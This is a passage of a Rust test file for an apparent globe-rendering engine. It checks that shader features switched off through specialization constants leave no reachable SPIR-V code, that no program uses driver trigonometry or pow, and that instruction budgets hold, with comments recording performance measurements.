        calls: &[glsl::FLOOR],
        certain: &[glsl::FLOOR],
        settings: &[],
    },
    // They read what a third shader has drawn, and mix a colour with another. (That its image is
    // not even named without them: `e2e_the_driver_hears_of_the_land_only_where_there_is_some`.)
    Part {
        name: "rivers",
        feature: Features::RIVERS,
        switch: 12,
        within: Some(10),
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    Part {
        name: "borders",
        feature: Features::BORDERS,
        switch: 13,
        within: Some(10),
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // Which way is across the Moon and at right angles to the sun. The steps from its edges to what
    // is beside them are smooth ones. (The aurora has both too.)
    Part {
        name: "moon",
        feature: Features::MOON,
        switch: 14,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::CROSS, glsl::SMOOTH_STEP],
        certain: &[glsl::CROSS, glsl::SMOOTH_STEP],
        settings: &[],
    },
    // Their light spreads like a bell, and that is an exponential. (Those of the air are the
    // atmosphere's.) Over how many pixels is worked out in the vertex shader.
    Part {
        name: "planets",
        feature: Features::PLANETS,
        switch: 15,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::EXP],
        certain: &[glsl::EXP],
        settings: &[],
    },
    // Which of the smaller copies of its image a pixel reads is a logarithm. The setting is how wide
    // that is. (That it is not even named without it: `e2e_the_driver_hears_of_the_land_only_where_there_is_some`.)
    Part {
        name: "relief",
        feature: Features::RELIEF,
        switch: 18,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::LOG2],
        certain: &[glsl::LOG2],
        settings: &[19],
    },
    // As rivers and borders.
    Part {
        name: "roads",
        feature: Features::ROADS,
        switch: 20,
        within: Some(10),
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // It looks up what the atmosphere works out otherwise ([`INSTEAD`]). (That the images are not even named
    // without it: `e2e_no_program_asks_for_an_image_that_it_does_not_look_at`.)
    Part {
        name: "table of the air",
        feature: Features::AIR_TABLE,
        switch: 21,
        within: Some(0),
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // It reads how far away a surface is that another program has drawn, and takes that instead of the place on the
    // ellipsoid. (That what it reads is not even named without it: `e2e_no_program_asks_for_an_image_that_it_does_not_look_at`.)
    Part {
        name: "surface of the ground",
        feature: Features::GROUND,
        switch: 23,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // How fine it is goes by a logarithm, as with the relief, and by powers of two.
    Part {
        name: "what covers the ground",
        feature: Features::COVER,
        switch: 24,
        within: Some(10),
        output: OutputMode::LinearHdr,
        calls: &[glsl::LOG2, glsl::EXP2],
        certain: &[glsl::LOG2, glsl::EXP2],
        settings: &[],
    },
    // The same without the powers.
    Part {
        name: "photos of the ground",
        feature: Features::PHOTOS,
        switch: 25,
        within: Some(F_GROUND),
        output: OutputMode::LinearHdr,
        calls: &[glsl::LOG2],
        certain: &[glsl::LOG2],
        settings: &[],
    },
];
/// Parts that have code for when all of them are on, by their switches. The air that the Moon
/// shines on belongs to the atmosphere as much as to the Moon. Out of a table it belongs to all three, for that light has a table
/// of its own: it is gone as soon as one of them is off. (These were pairs until 2026-12-24, when no part within another had
/// anything to do with a third.) A surface of the ground ends the way of a ray through an aurora,
/// moonlight falls on its slopes, and light and shadow as on a map get less where these have their own. Where it is known what covers
/// the ground there is none of the land's own ice.
const TOGETHER: &[&[u32]] = &[&[0, 14], &[0, 14, 21], &[5, 23], &[14, 23], &[18, 23], &[10, 11, 24]];
/// Parts that share code which is there when either of them is on, by their switches: how much of a pixel borders
/// cover and how much roads do is read at once.
const EITHER: &[(u32, u32)] = &[(13, 20)];
/// A part that does in its own way what the part does that it is within, by their switches: with it on, that
/// one's way is gone, and nobody reads the setting that comes third. (That is how many steps there are along a ray. How
/// many there are to the sun is still asked, for the light on the ground.)
const INSTEAD: &[(u32, u32, u32)] = &[(21, 0, 2)];
const OUTPUT_MODE: u32 = 4;
/// What the program has to do with an image of the aurora. It is no switch: 0 without one, 1 to
/// read it, 2 to fill it.
const AURORA_IMAGE: u32 = 22;
/// Whether the ground has a surface.
const F_GROUND: u32 = 23;

/// Rule 6 for the SPIR-V that ships: when a part's constant says "off", no path
/// leads to the part's code. (So it can be cut out, and is:
/// `e2e_the_driver_gets_the_parts_that_are_on_and_nothing_else`.)
#[test]
fn e2e_disabled_parts_are_unreachable_in_the_gpu_program() {
    let module = Module::parse(&GLOBE_FRAG).expect("the shipped fragment shader");
    let switches: Vec<u32> = PARTS.iter().map(|p| p.switch).collect();
    assert_eq!(
        module.switches().into_iter().collect::<Vec<_>>(),
        switches,
        "every boolean specialization constant switches a part listed here"
    );
    // (All of this is without an image of the aurora. With one there are two more programs, and the
    // next test is about them.)
    let reachable = |fixed: &[(u32, u32)]| -> Reachable {
        let fixed = [fixed, &[(AURORA_IMAGE, 0)]].concat();
        module.reachable(&fixed).unwrap_or_else(|e| panic!("globe.frag, {fixed:?}: {e}"))
    };

    // What disappears with a part, while no other is on but the one it is a part of.
    let own = |part: &Part| -> BTreeSet<_> {
        let with = |on: u32| -> Vec<(u32, u32)> {
            let state = |switch: u32| if switch == part.switch { on } else { u32::from(part.within == Some(switch)) };
            switches.iter().map(|switch| (*switch, state(*switch))).collect()
        };
        reachable(&with(1)).blocks().difference(reachable(&with(0)).blocks()).copied().collect()
    };
    // What is there only while all of them are on: without any one of them there is nothing of it.
    let shared: Vec<(&[u32], BTreeSet<_>)> = TOGETHER
        .iter()
        .map(|&together| {
            let without = |off: Option<u32>| -> BTreeSet<_> {
                let on = |switch: &u32| together.contains(switch) && off != Some(*switch);
                let fixed: Vec<(u32, u32)> = switches.iter().map(|switch| (*switch, u32::from(on(switch)))).collect();
                reachable(&fixed).blocks().clone()
            };
            let mut shared = without(None);
            for one in together {
                let there = without(Some(*one));
                shared.retain(|block| !there.contains(block));
            }
            assert!(!shared.is_empty(), "{together:?} have nothing together");
            (together, shared)
        })
        .collect();
    // What is there while either of two is on: each of them has it alone.
    let either: Vec<((u32, u32), BTreeSet<_>)> = EITHER
        .iter()
        .map(|&(one, other)| {
            let [first, second] = [one, other].map(|switch| own(PARTS.iter().find(|part| part.switch == switch).expect("a part")));
            let both: BTreeSet<_> = first.intersection(&second).copied().collect();
            assert!(!both.is_empty(), "{one} and {other} have nothing in common");
            assert!(both.len() < first.len().min(second.len()), "{one} or {other} has nothing of its own");
            ((one, other), both)
        })
        .collect();
    // What a part takes the place of, whatever else is on.
    let replaced = |switch: u32| -> BTreeSet<_> {
        let with = |on: u32| switches.iter().map(|other| (*other, if *other == switch { on } else { 1 })).collect::<Vec<_>>();
        reachable(&with(0)).blocks().difference(reachable(&with(1)).blocks()).copied().collect()
    };
    let instead: Vec<((u32, u32), BTreeSet<_>)> = INSTEAD.iter().map(|&(one, other, _)| ((one, other), replaced(one))).collect();
    assert!(instead.iter().all(|(_, blocks)| !blocks.is_empty()), "a part that is to take the place of something");
    // Every combination, worked out once: bit n says whether the nth part is on. Step counts and the output mode
    // are left open: this holds for every value they can have.
    let all: Vec<Reachable> = (0..1usize << switches.len())
        .map(|on| reachable(&switches.iter().enumerate().map(|(n, switch)| (*switch, (on >> n & 1) as u32)).collect::<Vec<_>>()))
        .collect();
    for (n, part) in PARTS.iter().enumerate() {
        let others: Vec<u32> = switches.iter().copied().filter(|s| *s != part.switch).collect();
        // What is within it goes with it.
        let inner: Vec<_> =
            PARTS.iter().filter(|inner| inner.within == Some(part.switch)).map(|inner| (inner.switch, own(inner))).collect();
        let own = own(part);
        assert!(!own.is_empty(), "{}: switching the part off removes no code", part.name);
        for without in (0..all.len()).filter(|combination| combination >> n & 1 == 0) {
            let (off, on) = (&all[without], &all[without | 1 << n]);
            let is_on = |switch: u32| switches.iter().zip(0..).any(|(s, n)| *s == switch && without >> n & 1 == 1);
            for &setting in part.settings {
                let own_way = !INSTEAD.iter().any(|(one, other, its)| (*other, *its) == (part.switch, setting) && is_on(*one));
                assert!(!off.reads_constant(setting), "{}: setting {setting} is still read with the part off", part.name);
                assert_eq!(on.reads_constant(setting), own_way, "{}: setting {setting} is read with the part on", part.name);
            }
            let vanishing: BTreeSet<_> = on.blocks().difference(off.blocks()).copied().collect();
            let mut expected: BTreeSet<_> = if part.within.is_none_or(is_on) {
                let inner = inner.iter().filter(|(switch, _)| is_on(*switch)).flat_map(|(_, blocks)| blocks);
                let others_are_on = |together: &[u32]| together.iter().all(|switch| *switch == part.switch || is_on(*switch));
                let shared = shared.iter().filter(|(together, _)| together.contains(&part.switch) && others_are_on(together));
                own.iter().chain(inner).chain(shared.flat_map(|(_, blocks)| blocks)).copied().collect()
            } else {
                BTreeSet::new()
            };
            // What the other one needs as well stays.
            let other_is_on = |one: u32, other: u32| one == part.switch && is_on(other);
            let is_with = |((one, other), _): &&((u32, u32), _)| other_is_on(*one, *other) || other_is_on(*other, *one);
            either.iter().filter(is_with).for_each(|(_, blocks)| expected.retain(|block| !blocks.contains(block)));
            // And what a part does in its own way is not there to begin with.
            for ((one, within), blocks) in &instead {
                if is_on(*one) && (is_on(*within) || part.switch == *within) {
                    expected.retain(|block| !blocks.contains(block));
                }
            }
            let with: Vec<u32> = others.iter().copied().filter(|other| is_on(*other)).collect();
            assert_eq!(vanishing, expected, "{}: what disappears with it depends on another part: {with:?} are on", part.name);
            // And what is there only without it.
            let back: BTreeSet<_> = off.blocks().difference(on.blocks()).copied().collect();
            let replaced = instead.iter().find(|((one, within), _)| *one == part.switch && is_on(*within));
            let replaced = replaced.map(|(_, blocks)| off.blocks().intersection(blocks).copied().collect()).unwrap_or_default();
            assert_eq!(back, replaced, "{}: what is there in its place: {with:?} are on", part.name);
        }

        // Its calls, with every other part off but the one it is a part of.
        let alone = |on: u32| {
            let others = others.iter().map(|s| (*s, u32::from(part.within == Some(*s))));
            reachable(&others.chain([(part.switch, on), (OUTPUT_MODE, part.output.encoding())]).collect::<Vec<_>>())
        };
        let (off, on) = (alone(0), alone(1));
        for &f in part.calls {
            assert_eq!(
                off.count_glsl(f),
                0,
                "{}: with the part off its code can still run (GLSL.std.450 function {f} is reachable)",
                part.name
            );
        }
        for &f in part.certain {
            assert!(on.count_glsl(f) > 0, "{}: with the part on its code must be reachable (GLSL.std.450 function {f} is not)", part.name);
        }

        // And "off" is what the engine really asks for, in every configuration.
        let outer = PARTS.iter().find(|outer| part.within == Some(outer.switch)).map_or(Features::NONE, |outer| outer.feature);
        let and_it = Features::ALL.with(part.feature);
        for features in [Features::NONE, Features::ATMOSPHERE, Features::GRATICULE, Features::ALL, outer, and_it, and_it.with(outer)] {
            for output in [OutputMode::LinearHdr, OutputMode::SdrSrgb, OutputMode::SdrSrgb10, OutputMode::Hdr10Pq] {
                for tier in 0..=MAX_TIER {
                    let key = pipeline_key(features, tier, output);
                    assert!(u32::from(key.spec_len) > part.switch);
                    // A float target is never dithered.
                    let does_something = part.feature != Features::DITHER || output != OutputMode::LinearHdr;
                    let on = features.contains(part.feature) && features.contains(outer) && does_something;
                    assert_eq!(key.spec[part.switch as usize], u32::from(on), "{}: {features:?}", part.name);
                }
            }
        }
    }
}

/// Rule 6 for the image of the aurora: the program that reads it has none of the code that works
/// out an aurora, and does not ask how many steps that takes. It has the same few blocks more than
/// one without any aurora, whatever else is on. The one that fills it has nothing of any other
/// part. And neither is any more than the other two ways when there is no image.
#[test]
fn e2e_an_image_of_the_aurora_is_absent_where_there_is_none() {
    let module = Module::parse(&GLOBE_FRAG).expect("the shipped fragment shader");
    let switches: Vec<u32> = PARTS.iter().map(|part| part.switch).collect();
    let aurora = PARTS.iter().find(|part| part.name == "aurora").expect("a part");
    let with = |on: &dyn Fn(u32) -> bool, image: u32| {
        let fixed: Vec<_> = switches.iter().map(|switch| (*switch, u32::from(on(*switch)))).chain([(AURORA_IMAGE, image)]).collect();
        module.reachable(&fixed).unwrap_or_else(|e| panic!("globe.frag, {fixed:?}: {e}"))
    };
    let only = |a: &Reachable, b: &Reachable| -> BTreeSet<_> { a.blocks().difference(b.blocks()).copied().collect() };
    let (nothing, works) = (with(&|_| false, 0), with(&|switch| switch == aurora.switch, 0));
    let reads = only(&with(&|_| false, 1), &nothing);
    // What both ways of getting at an aurora have: they add its light.
    let adds: BTreeSet<_> = reads.intersection(works.blocks()).copied().collect();
    assert!(!adds.is_empty() && adds.len() < reads.len(), "{} blocks add its light, and {} read it", adds.len(), reads.len());
    let steps = aurora.settings;
    assert!(!steps.is_empty() && steps.iter().all(|setting| works.reads_constant(*setting)));
    // Whatever else is on.
    for others in (0..1u32 << switches.len()).step_by(7) {
        let on = |switch: u32| switch != aurora.switch && switches.iter().zip(0..).any(|(s, n)| *s == switch && others >> n & 1 == 1);
        let (without, with_one) = (with(&on, 0), with(&on, 1));
        assert_eq!(only(&with_one, &without), reads, "{others:b}: what reads an aurora depends on another part");
        assert_eq!(only(&without, &with_one), [].into(), "{others:b}");
        assert!(!steps.iter().any(|setting| with_one.reads_constant(*setting)), "{others:b}: it asks for samples along a ray");
    }
    // What fills it.
    let fills = with(&|switch| switch == aurora.switch, 2);
    for part in PARTS.iter().filter(|part| part.switch != aurora.switch) {
        let is_with = |switch: u32| switch == part.switch || part.within == Some(switch);
        let without = with(&|switch| part.within == Some(switch), 0);
        let own = only(&with(&is_with, 0), &without);
        assert!(!own.is_empty() && own.is_disjoint(fills.blocks()), "{}: what fills an image has some of it", part.name);
    }
    assert!(reads.is_disjoint(fills.blocks()), "what fills an image reads one");
    // It has a few blocks of its own, and of those nobody else has any.
    let own = only(&fills, &works);
    assert!(!own.is_empty() && only(&works, &nothing).is_superset(&only(&fills, &nothing).difference(&own).copied().collect()));
    let everything = with(&|_| true, 0);
    assert!(own.is_disjoint(everything.blocks()) && own.is_disjoint(with(&|switch| switch != aurora.switch, 1).blocks()));
}

/// Sines, cosines, tangents and their inverses are as exact as a driver's makers like: Vulkan asks for
/// no more than 4096 times the error of a rounding in the inverse ones, and 0.0005 in a sine. With Mesa's
/// the aurora stood 1.4 km beside its place, and nothing here could tell, for SwiftShader's are good. So a
/// program computes angles of its own, by what all GPUs do alike (`angle` and `degrees_off` in
/// globe.frag), or does without them.
///
/// The aurora's three arc cosines are left. They only say whether a ray comes near the oval at all, with
/// half a degree to spare on either side.
///
/// Nor has any program a `pow`: compilers of some Adreno GPUs crash on it (`docs/DRIVERS.md`). Nor does one leave it to the
/// driver to pack four numbers of 8 bits into a word or to take them out again: that goes wrong now and then with Arm's.
#[test]
fn e2e_no_program_leaves_an_angle_to_the_driver() {
    let programs: [(&str, &[u32], usize); 23] = [
        ("globe.vert", &GLOBE_VERT, 0),
        ("globe.frag", &GLOBE_FRAG, 3),
        ("air_table.vert", &AIR_TABLE_VERT, 0),
        ("air_table.frag", &AIR_TABLE_FRAG, 0),
        ("land.vert", &LAND_VERT, 0),
        ("cover.vert", &COVER_VERT, 0),
        ("cover.frag", &COVER_FRAG, 0),
        ("line.vert", &LINE_VERT, 0),
        ("line.frag", &LINE_FRAG, 0),
        ("name.vert", &NAME_VERT, 0),
        ("name.frag", &NAME_FRAG, 0),
        ("enlarge.vert", &ENLARGE_VERT, 0),
        ("enlarge.frag", &ENLARGE_FRAG, 0),
        ("probe.vert", &PROBE_VERT, 0),
        ("probe.frag", &PROBE_FRAG, 0),
        ("wall.vert", &WALL_VERT, 0),
        ("wall.frag", &WALL_FRAG, 0),
        ("house.vert", &HOUSE_VERT, 0),
        ("house.frag", &HOUSE_FRAG, 0),
        ("ground.vert", &GROUND_VERT, 0),
        ("ground.frag", &GROUND_FRAG, 0),
        ("panel.vert", &PANEL_VERT, 0),
        ("panel.frag", &PANEL_FRAG, 0),
    ];
    // (A .glsl is a part of some of them.)
    let files = std::fs::read_dir(root().join("shaders")).unwrap().map(|file| file.unwrap().path());
    let sources = files.filter(|file| file.extension().is_none_or(|kind| kind != "glsl")).count();
    assert_eq!(programs.len(), sources, "a program is missing here");
    for (name, words, arc_cosines) in programs {
        let module = Module::parse(words).unwrap_or_else(|e| panic!("{name}: {e}"));
        let all = module.reachable(&[]).unwrap_or_else(|e| panic!("{name}: {e}"));
        for angle in glsl::SIN..=glsl::ATAN2 {
            let may = if angle == glsl::ACOS { arc_cosines } else { 0 };
            assert_eq!(all.count_glsl(angle), may, "{name} asks the driver for an angle: GLSL.std.450 function {angle}");
        }
        assert_eq!(all.count_glsl(glsl::POW), 0, "{name} has a pow(): GLSL.std.450 function {}", glsl::POW);
        for packs in [glsl::PACK_SNORM_4X8, glsl::PACK_UNORM_4X8, glsl::UNPACK_SNORM_4X8, glsl::UNPACK_UNORM_4X8] {
            assert_eq!(all.count_glsl(packs), 0, "{name} leaves four numbers in a word to the driver: GLSL.std.450 function {packs}");
        }
    }
}

/// The most a frame's program may consist of, for every set of parts, without
/// output encoding: instructions that do work, and loops, that can run. Budgets
/// are contracts (rule 7): work that slips out of a part's `if` shows here
/// whatever it is made of, where
/// `e2e_disabled_parts_are_unreachable_in_the_gpu_program` knows a part only by
/// the functions it calls. Raise a number only together with a measurement that
/// justifies it.
///
/// Until the aurora came, labels, branches and phis counted too (61, 105, 334
/// and 378 instructions for the first four). Every new part leaves some of
/// those behind in the others' programs, on constants, where they do nothing,
/// so the count was no measure of work. Counted as now, the program had 42, 80,
/// 244 and 282 before the aurora, and with it too.
///
/// One more in each keeps the light below what a half float can hold
/// (`e2e_no_exposure_leads_beyond_what_an_output_can_show`). The globe alone,
/// where one counts most, takes as long as before: 4.6 ms, and 8.3 ms for a
/// float target (300 frames, median of eight runs, 1280 x 720, SwiftShader).
///
/// 22 more, in the aurora, let a pixel see all that is in it, not what the ray in its
/// middle meets. Where the aurora stands on the edge of a far-away Earth, up to 3.6
/// times the light that should be there was in the picture, or a fiftieth of it, as the
/// rows happened to lie; now it is within 3%. A frame takes 0% to 2% longer.
///
/// 5 to 8 more count ways along a ray from its place nearest to the centre when the viewer is
/// far away. Before, the globe's edge was up to a pixel beside its place as seen from the Moon
/// through a long lens, and the air there wrong by up to a third; from 157 radii by up to
/// 90%. The bare globe takes 0.3 ms longer (3.3 instead of 3.0, best of 14 runs, 1280 x 720,
/// SwiftShader), and with all parts on nothing can be measured (44 ms).
///
/// Ice adds 10 to those of land, in a program of its own: where there is none in the picture,
/// land has as many as it had before.
///
/// Rivers add 5, and so do borders, each in programs of their own. How wide a line is, and how much
/// of a pixel it covers, is worked out by what draws the lines, for the pixels that they are in
/// (`docs/parts/lines.md`); here that is looked up and mixed in.
///
/// 10 more in each let every ray start out beside the Earth when the viewer is far away, where before it
/// came all the way from the viewer. Straight down it meets the ground half a metre beside its place now,
/// wherever the viewer is; from the Moon it was 39 m (`e2e_silhouette_is_as_exact_through_a_telescope`).
/// And 55 in the graticule and 30 in the aurora are angles made of what all GPUs compute alike.
/// Those were functions that each driver has its own of: with Mesa's, the aurora's edge was
/// 1.4 km beside its place. Nothing takes longer for all this. In processor time for a picture
/// (best of five runs of 15, 1280 x 720, SwiftShader) the bare globe takes 23 to 24 ms before and
/// after, with the graticule 30 instead of 33, with the aurora 355 instead of 365, with
/// all parts 253 instead of 255.
///
/// 19 more in the aurora are what it works out again, where before it was kept in registers. A
/// phone's GPU has too few for all that was in them, and wrote 62 to 85 numbers to memory for every
/// pixel. By a compiler for such GPUs a pixel at night takes 49 cycles of a Mali-G52 now and took 148,
/// and 15 of a Mali-G610 instead of 186 (`docs/PHONES.md`,
/// `e2e_no_program_keeps_more_than_a_phone_has_room_for`). On SwiftShader the night takes
/// as long as before (0.6% more, which is as much as measurements differ).
///
/// The Moon adds 140 and two loops, of four rounds and of two, whatever else is on. Most of them are for the few
/// pixels that show it: another one of the sky goes through 20, one of the ground through 8 for its
/// light. With an atmosphere there are 30 more, which let that light into the air. They cost 4% of a
/// frame by day, when nobody sees it, and by night as much as sunlight does (`docs/parts/moon.md`).
///
/// Points of light add 37. A pixel without one goes through a single one of them, one with a light and its
/// glare through all: the light itself is for pixels of the sky only, the glare is over all else. What else
/// they need is worked out for the three corners of each (`docs/parts/planets.md`, `stars.md`). They were 32 while
/// a glare looked as bright as it is strong and the Moon had none: 5 more make a logarithm of that, and one that
/// begins at the edge of a disc (`docs/parts/moon.md`). Who has no glare in the picture still goes through one.
///
/// Sets with an atmosphere have one more since there is no `pow` in the programs, and with the Moon's
/// light in it two (`docs/DRIVERS.md`): what it was is written as a root and a product now.
///
/// 5 of those with an atmosphere, 9 of the Moon's, and 7 more where both are, work out again what could be
/// kept: the sun's direction in unit space at every step through the air, and how light turns into the ray;
/// and a pixel's four rows on the Moon come one after another, not side by side. For that 56 numbers have to
/// be kept at a time with everything on, and before it were 63, more than a phone's GPU may have room for
/// (`docs/PHONES.md`).
///
/// 17 in each give a pixel its ray from where it is itself, and not from the corners of the triangle that it
/// is in: 5 that work it out, and 12 that fetch numbers or pick some out of a vector. (The aurora, the Moon and
/// the dithering ask for some of these numbers as well, and have 1 to 3 less than before.) So it is
/// the same ray in the triangle of the screen and in those of all lights, whatever a GPU does with corners.
/// Before, the edge of the Earth was in there once more, up to 1/32 of a pixel beside itself, and a star right
/// above it was missing (`docs/parts/globe.md`). Nothing takes longer for that. In processor time for a picture
/// (best of ten, 1280 x 720, SwiftShader) the bare globe has 22.1 ms and had 22.2, with the graticule 29.0
/// and 28.7, everything by day 301 and 302, by night 209 and 210.
///
/// 51 more, or 44 with the Moon, and two loops fewer, in sets with an atmosphere are a formula for how deep the
/// air is on the way to the sun (`docs/parts/atmosphere.md`). Every step through the air went that way in 2, 3, 4 or
/// 8 steps of its own. So a pixel goes through less: in the four tiers 1,403, 2,099, 3,143 and 7,319 numbers are
/// worked out for one that shows nothing but ground and air, and were 1,577, 2,849, 5,043 and 15,411. (The best
/// tier takes 40 steps through the air since then, and took 32.) In processor time for a picture
/// (the mean of six views, 1280 x 720, SwiftShader) that is 101, 132, 179 and 364 ms, and was 119, 182, 292 and 752.
///
/// Light and shadow on the ground add 109, whatever else is on it, and no loop: which way east and north
/// are, how large the pixel is on the ground and which of the smaller copies of the image that is, and what a
/// slope makes of the light (`docs/parts/relief.md`). A pixel of ground does 71 of them, or from close by,
/// where nine texels are mixed along a curve, 106. (Where the light comes from is worked out for the corners.)
///
/// Out of a table (`docs/parts/atmosphere.md`, "The table") the same air takes 72 less and no loop, in every tier. With the
/// Moon it is 40 less: its light in the air is in a table of its own, and they are for the nights on which one sees that.
///
/// A ground with a surface (`docs/parts/ground.md`) adds 30 to the bare globe: how far away it is, and which of the two is closer. Where
/// it has none one is left of that, and with an atmosphere two: values that could come from two places and come from one now
/// (`OpPhi` with one way in), which is no work.
/// What covers the ground adds 312 and three loops (`docs/parts/cover.md`): where a place is on its face and which level that asks
/// for, the row of the table that has the tile, one gather or four, how much each class has of the cells around, and their colours.
/// The loops are one or two levels, four cells after the other, and the way to a coarser tile while the right one is not there yet.
///
/// Photos of the ground add 183 and two loops (`docs/parts/photos.md`): the same place, level and row of a table, one look at an image that mixes
/// the four cells around by itself, and how long a pixel is on a slope. The loops are one or two levels, and the way to a coarser tile.
const PROGRAM_BUDGET: [(Features, usize, usize); 35] = [
    (Features::NONE, 78, 0),
    (Features::GRATICULE, 172, 0),
    (Features::ATMOSPHERE, 337, 1),
    (Features::ATMOSPHERE.with(Features::AIR_TABLE), 265, 0),
    (Features::ALL, 431, 1),
    (Features::ALL.with(Features::AIR_TABLE), 359, 0),
    (Features::AURORA, 638, 2),
    (Features::ALL.with(Features::AURORA), 991, 3),
    (Features::ALL.with(Features::AURORA).with(Features::AIR_TABLE), 919, 2),
    (Features::SUN, 121, 0),
    (Features::ALL.with(Features::AURORA).with(Features::SUN), 1034, 3),
    (Features::LAND, 92, 0),
    (Features::ALL.with(Features::AURORA).with(Features::SUN).with(Features::LAND), 1048, 3),
    (Features::LAND.with(Features::ICE), 102, 0),
    (Features::ALL.with(Features::AURORA).with(Features::SUN).with(Features::LAND).with(Features::ICE), 1058, 3),
    (Features::LAND.with(Features::RIVERS), 97, 0),
    (Features::LAND.with(Features::BORDERS), 97, 0),
    (
        Features::ALL
            .with(Features::AURORA)
            .with(Features::SUN)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS),
        1068,
        3,
    ),
    (Features::MOON, 218, 2),
    (Features::ATMOSPHERE.with(Features::MOON), 507, 3),
    (Features::ATMOSPHERE.with(Features::MOON).with(Features::AIR_TABLE), 467, 2),
    (Features::RELIEF, 187, 0),
    (
        Features::ALL
            .with(Features::AURORA)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS),
        1238,
        5,
    ),
    (Features::PLANETS, 115, 0),
    (
        Features::ALL
            .with(Features::AURORA)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS),
        1275,
        5,
    ),
    (Features::LAND.with(Features::ROADS), 100, 0),
    (Features::LAND.with(Features::BORDERS).with(Features::ROADS), 103, 0),
    (
        Features::ALL
            .with(Features::AURORA)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS)
            .with(Features::RELIEF)
            .with(Features::ROADS),
        1390,
        5,
    ),
    (
        Features::ALL
            .with(Features::AIR_TABLE)
            .with(Features::AURORA)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS)
            .with(Features::RELIEF)
            .with(Features::ROADS),
        1350,
        4,
    ),
    // By day.
    (
        Features::ALL
            .with(Features::AIR_TABLE)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS)
            .with(Features::RELIEF)
            .with(Features::ROADS),
        790,
        2,
    ),
    // On a surface of the ground, where there is no land yet and no table. (28 of these say whether that is green, rock or snow. While it was all green
    // there were 161 and 667.)
    (Features::GROUND, 189, 0),
    (Features::ALL.with(Features::SUN).with(Features::RELIEF).with(Features::GROUND), 695, 1),
    (Features::GROUND.with(Features::PHOTOS), 372, 2),
    (Features::LAND.with(Features::COVER), 404, 3),
    // By day, with what covers the ground.
    (
        Features::ALL
            .with(Features::AIR_TABLE)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::COVER)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS)
            .with(Features::RELIEF)
            .with(Features::ROADS),
        1104,
        5,
    ),
];

/// The same for the two programs that there are with an image of the aurora
/// (`docs/parts/aurora.md`, "Out of an image"): what fills it has the code of the aurora and
/// nothing else, and what reads it has so much more than the same without an aurora. (One less than until 2026-12-25: it does
/// not ask the image how large it is any more. That comes with the corners.)
const IMAGE_BUDGET: [(Features, u32, usize, usize); 3] = [
    (Features::AURORA, 2, 631, 2),
    (Features::ATMOSPHERE.with(Features::AIR_TABLE), 1, 288, 0),
    (
        Features::ALL
            .with(Features::AIR_TABLE)
            .with(Features::SUN)
            .with(Features::MOON)
            .with(Features::PLANETS)
            .with(Features::LAND)
            .with(Features::ICE)
            .with(Features::RIVERS)
            .with(Features::BORDERS)
            .with(Features::RELIEF)
            .with(Features::ROADS),
        1,
        813,
        2,
    ),
];

/// Instructions and loops of the shipped program that can run with these parts
/// and this output.
fn can_run(features: Features, output: OutputMode) -> (usize, usize) {
    can_run_with(features, 0, output)
}

/// The same with `image` for what it has to do with an image of the aurora.
fn can_run_with(features: Features, image: u32, output: OutputMode) -> (usize, usize) {
    let module = Module::parse(&GLOBE_FRAG).expect("the shipped fragment shader");
    // No tier goes to the sun in steps. (They are in the shader for the test that holds the formula against them.)
    assert!(atlas_globe::ATMOSPHERE_TIERS.iter().all(|tier| tier.sun_steps == 1));
    let on = |part: Features| u32::from(features.contains(part));
    let fixed = [
        (0, on(Features::ATMOSPHERE)),
        (1, on(Features::GRATICULE)),
        (3, 1),
        (5, on(Features::AURORA)),
        (7, on(Features::DITHER)),
        (8, on(Features::SUN)),
        (10, on(Features::LAND)),
        (11, on(Features::ICE)),
        (12, on(Features::RIVERS)),
        (13, on(Features::BORDERS)),
        (14, on(Features::MOON)),
        (15, on(Features::PLANETS)),
        (18, on(Features::RELIEF)),
        (20, on(Features::ROADS)),
        (21, on(Features::AIR_TABLE)),
        (AURORA_IMAGE, image),
        (F_GROUND, on(Features::GROUND)),
        (24, on(Features::COVER)),
        (25, on(Features::PHOTOS)),
        (OUTPUT_MODE, output.encoding()),
    ];
    let program = module.reachable(&fixed).unwrap_or_else(|e| panic!("{features:?}, {output:?}: {e}"));
    (program.instructions(), program.loops())
}

#[test]
fn e2e_the_gpu_program_stays_within_its_budget() {
    let actual = PROGRAM_BUDGET.map(|(features, ..)| {
        let (instructions, loops) = can_run(features, OutputMode::LinearHdr);
        (features, instructions, loops)
    });
    let within = actual.iter().zip(&PROGRAM_BUDGET).all(|(a, b)| a.1 <= b.1 && a.2 <= b.2);
    assert!(within, "(parts, instructions, loops) that can run: {actual:?}, budget: {PROGRAM_BUDGET:?}");
    // A budget far above the truth would let things slip in.
    let tight = actual.iter().zip(&PROGRAM_BUDGET).all(|(a, b)| b.1 <= a.1 + a.1 / 50 && b.2 == a.2);
    assert!(tight, "the program shrank, lower the budget with it: {actual:?}, budget: {PROGRAM_BUDGET:?}");
}

/// Likewise.
#[test]
